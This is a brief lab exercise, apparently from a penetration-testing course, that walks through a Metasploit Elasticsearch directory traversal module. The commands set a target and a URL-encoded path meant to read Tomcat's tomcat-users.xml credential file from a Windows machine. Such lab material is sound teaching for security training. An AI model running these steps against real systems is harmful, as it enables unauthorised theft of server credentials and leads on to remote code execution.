# Elastic search steal files with directory traversal

## Pre requisites
[Intro to Nmap and Metasploit](intro-nmap-metasploit)

## Intro

## Activity

    use auxillary/scanner/http/elasticsearch_traversal

# Needs to be url encoded because this is a http directory traversal hack

    set RHOST [IP of windows machine]
    set FILEPATH Program%20Files/Apache%20Software%20foundation/tomcat/apache-tomcat-8.0.33/conf/tomcat-users.xml

## Extensions

[Tomcat remote code execution](tomcat-remote-code-ex)
